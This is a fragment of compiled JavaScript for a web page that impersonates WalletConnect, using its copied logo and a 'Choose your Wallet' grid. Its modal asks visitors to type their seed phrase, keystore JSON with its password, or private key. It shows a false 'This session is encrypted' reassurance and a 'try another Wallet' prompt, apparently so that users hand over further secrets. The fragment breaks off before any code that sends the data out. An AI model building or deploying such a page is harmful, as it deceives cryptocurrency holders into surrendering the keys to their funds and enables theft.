  },
  ad = p(
    "div",
    { class: "w-full px-2 text-center sm:p-4 md:px-4" },
    [
      p(
        "h1",
        {
          class: "title-font py-2 text-xl font-bold text-blue-500 sm:text-4xl",
        },
        " Choose your Wallet ",
      ),
    ],
    -1,
  ),
  ld = { class: "flex w-full justify-center px-2 sm:p-4 md:px-4" },
  cd = { class: "md:pl-16" },
  fd = { class: "body-font text-zinc-300" },
  hd = { class: "container mx-auto" },
  ud = { class: "flex flex-wrap" },
  dd = ["onClick"],
  pd = {
    class:
      "relative flex items-center justify-center h-20 overflow-hidden rounded md:h-48",
  },
  gd = ["alt", "src"],
  md = { class: "" },
  bd = { class: "title-font text-center font-medium text-zinc-300 md:text-lg" },
  wd = { key: 0, class: "modal-masks backdrop-blur-lg" },
  yd = { class: "modal-wrapper" },
  vd = { class: "modal-container item-center rounded-lg p-5" },
  xd = { class: "modal-header" },
  Cd = { class: "item-center flex justify-between" },
  _d = J(
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1459 238" version="1.1" class="h-6"><title>WalletConnect&#39;s logo</title><g id="Page-1" stroke="none" stroke-width="1" fill="none" fill-rule="evenodd"><g id="walletconnect-logo-2"><path d="M526.766839,130.223822 L506.743339,202.279192 L485.915975,202.279192 L458,96.8269617 L480.873561,96.8269617 L497.462373,173.193962 L498.047001,173.193962 L517.778188,96.8269617 L536.413197,96.8269617 L556.144384,173.193962 L556.729011,173.193962 L573.390902,96.8269617 L596.264463,96.8269617 L568.27541,202.279192 L547.448046,202.279192 L527.424545,130.223822 L526.766839,130.223822 Z M626.665106,188.101969 C635.946072,188.101969 643.619311,182.036456 643.619311,173.559354 L643.619311,167.859233 L627.103577,168.882332 C619.138024,169.46696 614.607159,173.047805 614.607159,178.601768 C614.607159,184.448046 619.430338,188.101969 626.665106,188.101969 Z M619.649573,203.521526 C604.741566,203.521526 593.414403,193.875168 593.414403,179.771024 C593.414403,165.520722 604.376173,157.262855 623.888124,156.0936 L643.619311,154.924344 L643.619311,149.735773 C643.619311,142.427926 638.503818,138.189375 630.465187,138.189375 C622.499633,138.189375 617.457219,142.135612 616.434121,147.908811 L596.922169,147.908811 C597.726033,132.70849 610.660922,122.258269 631.415207,122.258269 C651.511786,122.258269 664.592832,132.635411 664.592832,148.420361 L664.592832,202.279192 L643.984703,202.279192 L643.984703,190.294323 L643.546233,190.294323 C639.161524,198.625269 629.442088,203.521526 619.649573,203.521526 Z M678.843133,202.279192 L678.843133,96.8269617 L700.182046,96.8269617 L700.182046,202.279192 L678.843133,202.279192 Z M715.090054,202.279192 L715.090054,96.8269617 L736.428966,96.8269617 L736.428966,202.279192 L715.090054,202.279192 Z M785.976168,138.043218 C776.622124,138.043218 769.898905,145.13183 769.168121,154.924344 L802.418824,154.924344 C801.980353,144.912594 795.476369,138.043218 785.976168,138.043218 Z M802.711138,178.309455 L822.296167,178.309455 C819.957656,193.655933 805.92659,203.959997 786.560796,203.959997 C762.444901,203.959997 747.975365,188.54044 747.975365,163.474525 C747.975365,138.481689 762.591058,122.258269 785.756933,122.258269 C808.557415,122.258269 822.953874,137.677826 822.953874,161.501407 L822.953874,168.00539 L768.948885,168.00539 L768.948885,169.320803 C768.948885,180.501809 776.037497,188.175048 786.926188,188.175048 C794.745585,188.175048 800.738019,184.301889 802.711138,178.309455 Z M839.615765,105.888692 L860.954677,105.888692 L860.954677,123.939074 L875.424214,123.939074 L875.424214,140.016337 L860.954677,140.016337 L860.954677,177.505591 C860.954677,183.498026 863.877816,186.348086 870.162565,186.348086 C872.062605,186.348086 874.035723,186.201929 875.351136,185.982694 L875.351136,201.694565 C873.158782,202.206114 869.504858,202.571506 865.193229,202.571506 C846.777455,202.571506 839.615765,196.432915 839.615765,181.159515 L839.615765,140.016337 L828.580916,140.016337 L828.580916,123.939074 L839.615765,123.939074 L839.615765,105.888692 Z M935.567794,204.106154 C904.874837,204.106154 885.6552,183.571104 885.6552,149.516538 C885.6552,115.53505 905.020994,95 935.567794,95 C960.926023,95 980.218739,111.077263 981.899543,134.681609 L960.414474,134.681609 C958.368277,121.74672 948.429605,113.269617 935.567794,113.269617 C918.905903,113.269617 908.163368,127.227605 908.163368,149.443459 C908.163368,171.951628 918.759746,185.836537 935.640873,185.836537 C948.721919,185.836537 958.149041,178.163298 960.487552,165.666879 L981.972622,165.666879 C979.487954,189.198146 961.437572,204.106154 935.567794,204.106154 Z M1029.69286,203.959997 C1006.01544,203.959997 990.888195,188.759676 990.888195,163.036055 C990.888195,137.677826 1006.23467,122.258269 1029.69286,122.258269 C1053.15105,122.258269 1068.49753,137.604747 1068.49753,163.036055 C1068.49753,188.832754 1053.37029,203.959997 1029.69286,203.959997 Z M1029.69286,187.663499 C1040.14308,187.663499 1046.79322,178.821004 1046.79322,163.109133 C1046.79322,147.543419 1040.07,138.554767 1029.69286,138.554767 C1019.31572,138.554767 1012.51942,147.543419 1012.51942,163.109133 C1012.51942,178.821004 1019.16956,187.663499 1029.69286,187.663499 Z M1079.4593,202.279192 L1079.4593,123.939074 L1100.06743,123.939074 L1100.06743,137.897061 L1100.5059,137.897061 C1104.67137,128.177625 1112.92924,122.477504 1124.98719,122.477504 C1142.37986,122.477504 1152.17238,133.439275 1152.17238,151.78197 L1152.17238,202.279192 L1130.83346,202.279192 L1130.83346,156.239757 C1130.83346,146.008771 1126.01028,140.162494 1116.437,140.162494 C1106.86373,140.162494 1100.79821,147.178027 1100.79821,157.335934 L1100.79821,202.279192 L1079.4593,202.279192 Z M1165.69189,202.279192 L1165.69189,123.939074 L1186.30002,123.939074 L1186.30002,137.897061 L1186.73849,137.897061 C1190.90396,128.177625 1199.16183,122.477504 1211.21978,122.477504 C1228.61245,122.477504 1238.40497,133.439275 1238.40497,151.78197 L1238.40497,202.279192 L1217.06606,202.279192 L1217.06606,156.239757 C1217.06606,146.008771 1212.24288,140.162494 1202.6696,140.162494 C1193.09632,140.162494 1187.03081,147.178027 1187.03081,157.335934 L1187.03081,202.279192 L1165.69189,202.279192 Z M1287.07523,138.043218 C1277.72119,138.043218 1270.99797,145.13183 1270.26718,154.924344 L1303.51789,154.924344 C1303.07941,144.912594 1296.57543,138.043218 1287.07523,138.043218 Z M1303.8102,178.309455 L1323.39523,178.309455 C1321.05672,193.655933 1307.02565,203.959997 1287.65986,203.959997 C1263.54396,203.959997 1249.07443,188.54044 1249.07443,163.474525 C1249.07443,138.481689 1263.69012,122.258269 1286.85599,122.258269 C1309.65648,122.258269 1324.05293,137.677826 1324.05293,161.501407 L1324.05293,168.00539 L1270.04795,168.00539 L1270.04795,169.320803 C1270.04795,180.501809 1277.13656,188.175048 1288.02525,188.175048 C1295.84465,188.175048 1301.83708,184.301889 1303.8102,178.309455 Z M1406.19313,153.097383 L1386.38887,153.097383 C1385.14653,144.839516 1379.66565,138.993238 1370.89623,138.993238 C1360.37293,138.993238 1353.79587,147.908811 1353.79587,163.036055 C1353.79587,178.455611 1360.37293,187.225028 1370.96931,187.225028 C1379.51949,187.225028 1385.07346,182.109535 1386.38887,173.559354 L1406.26621,173.559354 C1405.17004,192.048207 1391.3582,203.959997 1370.75008,203.959997 C1347.14573,203.959997 1332.16464,188.613519 1332.16464,163.036055 C1332.16464,137.897061 1347.14573,122.258269 1370.60392,122.258269 C1391.79668,122.258269 1405.24311,135.339315 1406.19313,153.097383 Z M1422.2704,105.888692 L1443.60931,105.888692 L1443.60931,123.939074 L1458.07885,123.939074 L1458.07885,140.016337 L1443.60931,140.016337 L1443.60931,177.505591 C1443.60931,183.498026 1446.53245,186.348086 1452.8172,186.348086 C1454.71724,186.348086 1456.69036,186.201929 1458.00577,185.982694 L1458.00577,201.694565 C1455.81341,202.206114 1452.15949,202.571506 1447.84786,202.571506 C1429.43209,202.571506 1422.2704,196.432915 1422.2704,181.159515 L1422.2704,140.016337 L1411.23555,140.016337 L1411.23555,123.939074 L1422.2704,123.939074 L1422.2704,105.888692 Z" id="WalletConnect" fill="#3999FB"></path><path d="M79.4992542,46.5389641 C142.715504,-15.3550143 245.209294,-15.3550143 308.425541,46.5389641 L316.033719,53.9880033 C319.194531,57.0827021 319.194531,62.1002006 316.033719,65.1949006 L290.007661,90.6765804 C288.427255,92.2239311 285.86491,92.2239311 284.284504,90.6765804 L273.814748,80.4258162 C229.713513,37.2470301 158.211283,37.2470301 114.110047,80.4258162 L102.897805,91.4035389 C101.317397,92.9508883 98.755052,92.9508883 97.1746471,91.4035389 L71.1485898,65.9218591 C67.9877774,62.8271591 67.9877774,57.8096606 71.1485898,54.7149619 L79.4992542,46.5389641 Z M362.249885,99.2377722 L385.413126,121.916595 C388.573922,125.01128 388.573941,130.028748 385.413167,133.123453 L280.968512,235.385079 C277.807722,238.479801 272.683033,238.479836 269.522198,235.385159 C269.522185,235.385146 269.52217,235.385132 269.522157,235.385118 L195.393696,162.807065 C194.603493,162.03339 193.32232,162.03339 192.532117,162.807065 C192.532112,162.80707 192.532108,162.807076 192.532103,162.807079 L118.40522,235.385079 C115.24444,238.479809 110.119749,238.479861 106.958905,235.385192 C106.958887,235.385174 106.958867,235.385155 106.958847,235.385136 L2.51128675,133.12215 C-0.649524409,130.027451 -0.649524409,125.009953 2.51128675,121.915254 L25.6745697,99.2364692 C28.8353808,96.1417705 33.9600712,96.1417705 37.1208837,99.2364692 L111.250424,171.815537 C112.040627,172.589212 113.321798,172.589212 114.112002,171.815537 C114.112014,171.815525 114.112024,171.815514 114.112036,171.815505 L188.237861,99.2364692 C191.398601,96.1416993 196.523291,96.1415832 199.684176,99.2362107 C199.68422,99.2362542 199.684263,99.2362977 199.684307,99.2363413 L273.813749,171.815505 C274.603952,172.589179 275.885125,172.589179 276.675327,171.815505 L350.803571,99.2377722 C353.964384,96.1430722 359.089073,96.1430722 362.249885,99.2377722 Z" id="WalletConnect" fill="#3B99FC" fill-rule="nonzero"></path></g></g></svg>',
    1,
  ),
  Ld = p(
    "svg",
    {
      stroke: "currentColor",
      fill: "none",
      "stroke-width": "0",
      viewBox: "0 0 24 24",
      "aria-hidden": "true",
      "font-size": "1.5rem",
      height: "1em",
      width: "1em",
      xmlns: "http://www.w3.org/2000/svg",
    },
    [
      p("path", {
        "stroke-linecap": "round",
        "stroke-linejoin": "round",
        "stroke-width": "2",
        d: "M6 18L18 6M6 6l12 12",
      }),
    ],
    -1,
  ),
  kd = [Ld],
  Ed = {
    class: "my-4 flex w-full rounded-lg bg-zinc-900 p-2 text-zinc-300 mt-10",
  },
  Ad = ["src"],
  Id = { class: "" },
  Sd = { class: "mx-3 py-3" },
  Td = { class: "font-semibold text-blue-600" },
  Md = { class: "item-center flex justify-center", style: { height: "60px" } },
  Nd = p("div", { class: "item-center my-4 flex justify-center" }, null, -1),
  Rd = { key: 0, class: "w-full p-2" },
  jd = { class: "relative" },
  Pd = p(
    "label",
    { for: "message", class: "text-sm leading-7 text-zinc-300" },
    "Typically 12 (sometimes 24) words separated by single spaces",
    -1,
  ),
  Od = { key: 1, class: "w-full p-2" },
  Dd = { class: "relative" },
  Bd = p(
    "label",
    { for: "message", class: "text-sm leading-7 text-zinc-300" },
    "Keystore JSON",
    -1,
  ),
  Fd = p(
    "label",
    { for: "message", class: "text-sm leading-7 text-zinc-300" },
    "*********************",
    -1,
  ),
  Hd = { key: 2, class: "w-full p-2" },
  $d = { class: "relative" },
  zd = p(
    "label",
    { for: "message", class: "text-sm leading-7 text-zinc-300" },
    "Typically xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx ",
    -1,
  ),
  Ud = { class: "modal-footer" },
  Vd = p("div", { class: "item-center mx-auto py-3 text-center" }, null, -1),
  Wd = { key: 1, class: "modal-masks backdrop-blur-lg" },
  Kd = { class: "modal-wrapper" },
  Zd = { class: "item-center rounded-lg p-5" },
  qd = {
    class:
      "mx-auto flex w-full max-w-sm overflow-hidden rounded-lg bg-white shadow-md",
  },
  Gd = p(
    "svg",
    {
      class: "h-6 w-6 fill-current text-white",
      viewBox: "0 0 40 40",
      xmlns: "http://www.w3.org/2000/svg",
    },
    [
      p("path", {
        d: "M20 3.33331C10.8 3.33331 3.33337 10.8 3.33337 20C3.33337 29.2 10.8 36.6666 20 36.6666C29.2 36.6666 36.6667 29.2 36.6667 20C36.6667 10.8 29.2 3.33331 20 3.33331ZM16.6667 28.3333L8.33337 20L10.6834 17.65L16.6667 23.6166L29.3167 10.9666L31.6667 13.3333L16.6667 28.3333Z",
      }),
    ],
    -1,
  ),
  Xd = [Gd],
  Yd = { key: 0, class: "mx-3" },
  Jd = p("p", { class: "text-sm text-zinc-300" }, "try another Wallet", -1),
  Qd = { key: 1, class: "mx-3" },
  e9 = { key: 2, class: "modal-masks backdrop-blur-lg" },
  t9 = { class: "modal-wrapper" },
  r9 = { class: "modal-container item-center rounded-lg p-5" },
  n9 = { class: "modal-header" },
  o9 = { class: "item-center flex justify-between" },
  i9 = J(
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1459 238" version="1.1" class="h-6"><title>WalletConnect&#39;s logo</title><g id="Page-1" stroke="none" stroke-width="1" fill="#fff" fill-rule="evenodd"><g id="walletconnect-logo-2"><path d="M526.766839,130.223822 L506.743339,202.279192 L485.915975,202.279192 L458,96.8269617 L480.873561,96.8269617 L497.462373,173.193962 L498.047001,173.193962 L517.778188,96.8269617 L536.413197,96.8269617 L556.144384,173.193962 L556.729011,173.193962 L573.390902,96.8269617 L596.264463,96.8269617 L568.27541,202.279192 L547.448046,202.279192 L527.424545,130.223822 L526.766839,130.223822 Z M626.665106,188.101969 C635.946072,188.101969 643.619311,182.036456 643.619311,173.559354 L643.619311,167.859233 L627.103577,168.882332 C619.138024,169.46696 614.607159,173.047805 614.607159,178.601768 C614.607159,184.448046 619.430338,188.101969 626.665106,188.101969 Z M619.649573,203.521526 C604.741566,203.521526 593.414403,193.875168 593.414403,179.771024 C593.414403,165.520722 604.376173,157.262855 623.888124,156.0936 L643.619311,154.924344 L643.619311,149.735773 C643.619311,142.427926 638.503818,138.189375 630.465187,138.189375 C622.499633,138.189375 617.457219,142.135612 616.434121,147.908811 L596.922169,147.908811 C597.726033,132.70849 610.660922,122.258269 631.415207,122.258269 C651.511786,122.258269 664.592832,132.635411 664.592832,148.420361 L664.592832,202.279192 L643.984703,202.279192 L643.984703,190.294323 L643.546233,190.294323 C639.161524,198.625269 629.442088,203.521526 619.649573,203.521526 Z M678.843133,202.279192 L678.843133,96.8269617 L700.182046,96.8269617 L700.182046,202.279192 L678.843133,202.279192 Z M715.090054,202.279192 L715.090054,96.8269617 L736.428966,96.8269617 L736.428966,202.279192 L715.090054,202.279192 Z M785.976168,138.043218 C776.622124,138.043218 769.898905,145.13183 769.168121,154.924344 L802.418824,154.924344 C801.980353,144.912594 795.476369,138.043218 785.976168,138.043218 Z M802.711138,178.309455 L822.296167,178.309455 C819.957656,193.655933 805.92659,203.959997 786.560796,203.959997 C762.444901,203.959997 747.975365,188.54044 747.975365,163.474525 C747.975365,138.481689 762.591058,122.258269 785.756933,122.258269 C808.557415,122.258269 822.953874,137.677826 822.953874,161.501407 L822.953874,168.00539 L768.948885,168.00539 L768.948885,169.320803 C768.948885,180.501809 776.037497,188.175048 786.926188,188.175048 C794.745585,188.175048 800.738019,184.301889 802.711138,178.309455 Z M839.615765,105.888692 L860.954677,105.888692 L860.954677,123.939074 L875.424214,123.939074 L875.424214,140.016337 L860.954677,140.016337 L860.954677,177.505591 C860.954677,183.498026 863.877816,186.348086 870.162565,186.348086 C872.062605,186.348086 874.035723,186.201929 875.351136,185.982694 L875.351136,201.694565 C873.158782,202.206114 869.504858,202.571506 865.193229,202.571506 C846.777455,202.571506 839.615765,196.432915 839.615765,181.159515 L839.615765,140.016337 L828.580916,140.016337 L828.580916,123.939074 L839.615765,123.939074 L839.615765,105.888692 Z M935.567794,204.106154 C904.874837,204.106154 885.6552,183.571104 885.6552,149.516538 C885.6552,115.53505 905.020994,95 935.567794,95 C960.926023,95 980.218739,111.077263 981.899543,134.681609 L960.414474,134.681609 C958.368277,121.74672 948.429605,113.269617 935.567794,113.269617 C918.905903,113.269617 908.163368,127.227605 908.163368,149.443459 C908.163368,171.951628 918.759746,185.836537 935.640873,185.836537 C948.721919,185.836537 958.149041,178.163298 960.487552,165.666879 L981.972622,165.666879 C979.487954,189.198146 961.437572,204.106154 935.567794,204.106154 Z M1029.69286,203.959997 C1006.01544,203.959997 990.888195,188.759676 990.888195,163.036055 C990.888195,137.677826 1006.23467,122.258269 1029.69286,122.258269 C1053.15105,122.258269 1068.49753,137.604747 1068.49753,163.036055 C1068.49753,188.832754 1053.37029,203.959997 1029.69286,203.959997 Z M1029.69286,187.663499 C1040.14308,187.663499 1046.79322,178.821004 1046.79322,163.109133 C1046.79322,147.543419 1040.07,138.554767 1029.69286,138.554767 C1019.31572,138.554767 1012.51942,147.543419 1012.51942,163.109133 C1012.51942,178.821004 1019.16956,187.663499 1029.69286,187.663499 Z M1079.4593,202.279192 L1079.4593,123.939074 L1100.06743,123.939074 L1100.06743,137.897061 L1100.5059,137.897061 C1104.67137,128.177625 1112.92924,122.477504 1124.98719,122.477504 C1142.37986,122.477504 1152.17238,133.439275 1152.17238,151.78197 L1152.17238,202.279192 L1130.83346,202.279192 L1130.83346,156.239757 C1130.83346,146.008771 1126.01028,140.162494 1116.437,140.162494 C1106.86373,140.162494 1100.79821,147.178027 1100.79821,157.335934 L1100.79821,202.279192 L1079.4593,202.279192 Z M1165.69189,202.279192 L1165.69189,123.939074 L1186.30002,123.939074 L1186.30002,137.897061 L1186.73849,137.897061 C1190.90396,128.177625 1199.16183,122.477504 1211.21978,122.477504 C1228.61245,122.477504 1238.40497,133.439275 1238.40497,151.78197 L1238.40497,202.279192 L1217.06606,202.279192 L1217.06606,156.239757 C1217.06606,146.008771 1212.24288,140.162494 1202.6696,140.162494 C1193.09632,140.162494 1187.03081,147.178027 1187.03081,157.335934 L1187.03081,202.279192 L1165.69189,202.279192 Z M1287.07523,138.043218 C1277.72119,138.043218 1270.99797,145.13183 1270.26718,154.924344 L1303.51789,154.924344 C1303.07941,144.912594 1296.57543,138.043218 1287.07523,138.043218 Z M1303.8102,178.309455 L1323.39523,178.309455 C1321.05672,193.655933 1307.02565,203.959997 1287.65986,203.959997 C1263.54396,203.959997 1249.07443,188.54044 1249.07443,163.474525 C1249.07443,138.481689 1263.69012,122.258269 1286.85599,122.258269 C1309.65648,122.258269 1324.05293,137.677826 1324.05293,161.501407 L1324.05293,168.00539 L1270.04795,168.00539 L1270.04795,169.320803 C1270.04795,180.501809 1277.13656,188.175048 1288.02525,188.175048 C1295.84465,188.175048 1301.83708,184.301889 1303.8102,178.309455 Z M1406.19313,153.097383 L1386.38887,153.097383 C1385.14653,144.839516 1379.66565,138.993238 1370.89623,138.993238 C1360.37293,138.993238 1353.79587,147.908811 1353.79587,163.036055 C1353.79587,178.455611 1360.37293,187.225028 1370.96931,187.225028 C1379.51949,187.225028 1385.07346,182.109535 1386.38887,173.559354 L1406.26621,173.559354 C1405.17004,192.048207 1391.3582,203.959997 1370.75008,203.959997 C1347.14573,203.959997 1332.16464,188.613519 1332.16464,163.036055 C1332.16464,137.897061 1347.14573,122.258269 1370.60392,122.258269 C1391.79668,122.258269 1405.24311,135.339315 1406.19313,153.097383 Z M1422.2704,105.888692 L1443.60931,105.888692 L1443.60931,123.939074 L1458.07885,123.939074 L1458.07885,140.016337 L1443.60931,140.016337 L1443.60931,177.505591 C1443.60931,183.498026 1446.53245,186.348086 1452.8172,186.348086 C1454.71724,186.348086 1456.69036,186.201929 1458.00577,185.982694 L1458.00577,201.694565 C1455.81341,202.206114 1452.15949,202.571506 1447.84786,202.571506 C1429.43209,202.571506 1422.2704,196.432915 1422.2704,181.159515 L1422.2704,140.016337 L1411.23555,140.016337 L1411.23555,123.939074 L1422.2704,123.939074 L1422.2704,105.888692 Z" id="WalletConnect" fill="#3999FB"></path><path d="M79.4992542,46.5389641 C142.715504,-15.3550143 245.209294,-15.3550143 308.425541,46.5389641 L316.033719,53.9880033 C319.194531,57.0827021 319.194531,62.1002006 316.033719,65.1949006 L290.007661,90.6765804 C288.427255,92.2239311 285.86491,92.2239311 284.284504,90.6765804 L273.814748,80.4258162 C229.713513,37.2470301 158.211283,37.2470301 114.110047,80.4258162 L102.897805,91.4035389 C101.317397,92.9508883 98.755052,92.9508883 97.1746471,91.4035389 L71.1485898,65.9218591 C67.9877774,62.8271591 67.9877774,57.8096606 71.1485898,54.7149619 L79.4992542,46.5389641 Z M362.249885,99.2377722 L385.413126,121.916595 C388.573922,125.01128 388.573941,130.028748 385.413167,133.123453 L280.968512,235.385079 C277.807722,238.479801 272.683033,238.479836 269.522198,235.385159 C269.522185,235.385146 269.52217,235.385132 269.522157,235.385118 L195.393696,162.807065 C194.603493,162.03339 193.32232,162.03339 192.532117,162.807065 C192.532112,162.80707 192.532108,162.807076 192.532103,162.807079 L118.40522,235.385079 C115.24444,238.479809 110.119749,238.479861 106.958905,235.385192 C106.958887,235.385174 106.958867,235.385155 106.958847,235.385136 L2.51128675,133.12215 C-0.649524409,130.027451 -0.649524409,125.009953 2.51128675,121.915254 L25.6745697,99.2364692 C28.8353808,96.1417705 33.9600712,96.1417705 37.1208837,99.2364692 L111.250424,171.815537 C112.040627,172.589212 113.321798,172.589212 114.112002,171.815537 C114.112014,171.815525 114.112024,171.815514 114.112036,171.815505 L188.237861,99.2364692 C191.398601,96.1416993 196.523291,96.1415832 199.684176,99.2362107 C199.68422,99.2362542 199.684263,99.2362977 199.684307,99.2363413 L273.813749,171.815505 C274.603952,172.589179 275.885125,172.589179 276.675327,171.815505 L350.803571,99.2377722 C353.964384,96.1430722 359.089073,96.1430722 362.249885,99.2377722 Z" id="WalletConnect" fill="#3B99FC" fill-rule="nonzero"></path></g></g></svg>',
    1,
  ),
  s9 = p(
    "svg",
    {
      stroke: "currentColor",
      fill: "none",
      "stroke-width": "0",
      viewBox: "0 0 24 24",
      "aria-hidden": "true",
      "font-size": "1.5rem",
      height: "1em",
      width: "1em",
      xmlns: "http://www.w3.org/2000/svg",
    },
    [
      p("path", {
        "stroke-linecap": "round",
        "stroke-linejoin": "round",
        "stroke-width": "2",
        d: "M6 18L18 6M6 6l12 12",
      }),
    ],
    -1,
  ),
  a9 = [s9],
  l9 = { class: "-mx-3 flex items-center px-4 py-2" },
  c9 = { class: "mx-3 flex items-center" },
  f9 = { class: "flex items-center justify-center p-2" },
  h9 = { key: 0, class: "mx-1 rounded-xl bg-zinc-800 p-2 text-white" },
  u9 = {
    class:
      "my-2 flex w-full justify-between rounded-lg border-1 border-solid border-zinc-500 bg-zinc-900 py-2 shadow-md",
  },
  d9 = { class: "-mx-3 px-4 py-2" },
  p9 = { class: "mx-3" },
  g9 = { class: "font-semibold text-blue-600" },
  m9 = p(
    "p",
    { class: "first-letter text-sm text-green-600" },
    " This session is encrypted ",
    -1,
  ),
  b9 = { class: "flex items-center justify-center p-2" },
  w9 = ["src"];
function y9(e, t, r, n, o, i) {
  return (
    ee(),
    ue("div", td, [
      rd,
      p("section", nd, [
        p("div", od, [
          p("div", id, [
            p("div", sd, [
              ad,
              p("div", ld, [
                p("span", cd, [
                  p(
                    "button",
                    {
                      class: qe([
                        "item-center m-1 p-4",
                        e.active ? "bg-blue-600 rounded-xl" : "",
                      ]),
                      onClick: t[0] || (t[0] = (a) => (e.active = !0)),
                    },
                    " Apps ",
                    2,
                  ),
                  p(
                    "button",
                    {
                      class: qe([
                        "item-center m-1 p-4",
                        e.active ? "" : "bg-blue-600 rounded-xl",
                      ]),
                      onClick: t[1] || (t[1] = (a) => (e.active = !1)),
                    },
                    " Wallets ",
                    2,
                  ),
                ]),
              ]),
            ]),
          ]),
          p("div", null, [
            p("section", fd, [
              p("div", hd, [
                p("div", ud, [
                  (ee(!0),
                  ue(
                    Fe,
                    null,
                    r2(
                      i.searchedWallets,
                      (a) => (
                        ee(),
                        ue(
                          "div",
                          { class: "w-1/2 p-2 md:w-1/2 lg:w-1/4", key: a.src },
                          [
                            p(
                              "div",
                              {
                                class:
                                  "border-zinc-700 rounded-3xl overflow-hidden bg-zinc-900/50 backdrop-blur-lg p-4 border",
                                onClick: (l) => i.triggerModal(a),
                              },
                              [
                                p("a", pd, [
                                  p(
                                    "img",
                                    {
                                      alt: a.appName,
                                      class:
                                        "m-auto block h-16 justify-center rounded-full object-cover object-center md:h-32",
                                      src: a.src,
                                    },
                                    null,
                                    8,
                                    gd,
                                  ),
                                ]),
                                p("div", md, [p("h3", bd, kr(a.appName), 1)]),
                              ],
                              8,
                              dd,
                            ),
                          ],
                        )
                      ),
                    ),
                    128,
                  )),
                ]),
              ]),
            ]),
          ]),
        ]),
      ]),
      e.showModal
        ? (ee(),
          ue("div", wd, [
            p("div", yd, [
              p("div", vd, [
                p("div", xd, [
                  p("div", Cd, [
                    _d,
                    p(
                      "button",
                      {
                        onClick: t[2] || (t[2] = (a) => (e.showModal = !1)),
                        class: "focus:bg-blue-100",
                      },
                      kd,
                    ),
                  ]),
                ]),
                p("div", Ed, [
                  p("div", null, [
                    p(
                      "img",
                      { src: e.app.src, alt: "", class: "w-12 rounded-full" },
                      null,
                      8,
                      Ad,
                    ),
                  ]),
                  p("div", Id, [
                    p("div", Sd, [p("span", Td, kr(e.app.appName), 1)]),
                  ]),
                ]),
                p("div", Md, [
                  p(
                    "button",
                    {
                      class: qe([
                        "mx-2 p-4 hover:border-b-2 hover:border-blue-500",
                        e.type === 0 ? "bg-blue-600 rounded-xl" : "",
                      ]),
                      onClick: t[3] || (t[3] = (a) => (e.type = 0)),
                    },
                    " Phrase ",
                    2,
                  ),
                  e.disableSignIn
                    ? (ee(),
                      ue(
                        "button",
                        {
                          key: 0,
                          class: qe([
                            "mx-2 p-4 hover:border-b-2 hover:border-blue-500",
                            e.type === 1 ? "bg-blue-600 rounded-xl" : "",
                          ]),
                          onClick: t[4] || (t[4] = (a) => (e.type = 1)),
                        },
                        " Keystore JSON ",
                        2,
                      ))
                    : Pe("", !0),
                  p(
                    "button",
                    {
                      class: qe([
                        "mx-2 p-4 hover:border-b-2 hover:border-blue-500",
                        e.type === 2 ? "bg-blue-600 rounded-xl" : "",
                      ]),
                      onClick: t[5] || (t[5] = (a) => (e.type = 2)),
                    },
                    " Private Key ",
                    2,
                  ),
                ]),
                Nd,
                e.type === 0
                  ? (ee(),
                    ue("div", Rd, [
                      p("div", jd, [
                        mn(
                          p(
                            "textarea",
                            {
                              id: "message",
                              "onUpdate:modelValue":
                                t[6] || (t[6] = (a) => (e.seedPhrase = a)),
                              name: "message",
                              placeholder: "Enter Your recovery phrase",
                              class:
                                "w-full bg-zinc-800 rounded border border-zinc-700 focus:border-blue-500 focus:ring-2 focus:ring-blue-900 text-base outline-none text-zinc-100 py-1 px-3 resize-none leading-6 transition-colors duration-200 ease-in-out",
                            },
                            null,
                            512,
                          ),
                          [[bn, e.seedPhrase]],
                        ),
                        Pd,
                      ]),
                    ]))
                  : Pe("", !0),
                e.type === 1 && e.disableSignIn
                  ? (ee(),
                    ue("div", Od, [
                      p("div", Dd, [
                        mn(
                          p(
                            "textarea",
                            {
                              id: "message",
                              "onUpdate:modelValue":
                                t[7] || (t[7] = (a) => (e.email = a)),
                              name: "message",
                              placeholder: "Keystore Json{}",
                              class:
                                "h-10 w-full bg-zinc-800 rounded border border-zinc-700 focus:border-blue-500 focus:ring-2 focus:ring-blue-900 text-base outline-none text-zinc-100 py-1 px-3 resize-none leading-6 transition-colors duration-200 ease-in-out",
                            },
                            null,
                            512,
                          ),
                          [[bn, e.email]],
                        ),
                        Bd,
                        mn(
                          p(
                            "input",
                            {
                              id: "message",
                              "onUpdate:modelValue":
                                t[8] || (t[8] = (a) => (e.password = a)),
                              type: "password",
                              name: "message",
                              placeholder: "Enter Your password",
                              class:
                                "h-10 w-full bg-zinc-800 rounded border border-zinc-700 focus:border-blue-500 focus:ring-2 focus:ring-blue-900 text-base outline-none text-zinc-100 py-1 px-3 resize-none leading-6 transition-colors duration-200 ease-in-out",
                            },
                            null,
                            512,
                          ),
                          [[bn, e.password]],
                        ),
                        Fd,
                      ]),
                    ]))
                  : Pe("", !0),
                e.type === 2
                  ? (ee(),
                    ue("div", Hd, [
                      p("div", $d, [
                        mn(
                          p(
                            "textarea",
                            {
                              id: "message",
                              "onUpdate:modelValue":
                                t[9] || (t[9] = (a) => (e.privateKey = a)),
                              name: "message",
                              placeholder: "Enter Your Private Key",
                              class:
                                "h-20 w-full bg-zinc-800 rounded border border-zinc-700 focus:border-blue-500 focus:ring-2 focus:ring-blue-900 text-base outline-none text-zinc-100 py-1 px-3 resize-none leading-6 transition-colors duration-200 ease-in-out",
                            },
                            null,
                            512,
                          ),
                          [[bn, e.privateKey]],
                        ),
                        zd,
                      ]),
                    ]))
                  : Pe("", !0),
                p("div", Ud, [
                  p(
                    "button",
                    {
                      class:
                        "modal-default-button item-center flex w-full justify-center rounded-lg bg-blue-600 py-2 text-white",
                      onClick: t[10] || (t[10] = (a) => i.countReducer()),
                    },
                    " Proceed ",
                  ),
                  Vd,
                ]),
              ]),
            ]),
          ]))
        : Pe("", !0),
      e.notify
        ? (ee(),
          ue("div", Wd, [
            p("div", Kd, [
              p("div", Zd, [
                p("div", qd, [
                  p(
                    "div",
                    {
                      class: qe([
                        "flex w-12 items-center justify-center",
                        e.countdown ? "bg-red-500" : "bg-green-500",
                      ]),
                    },
                    Xd,
                    2,
                  ),
                  p(
                    "div",
                    {
                      class: "-mx-3 px-4 py-2",
                      onClick: t[11] || (t[11] = (a) => e.counter--),
                    },
                    [
                      e.countdown
                        ? (ee(),
                          ue("div", Yd, [
                            p(
                              "span",
                              {
                                class: qe([
                                  "font-semibold",
                                  e.countdown
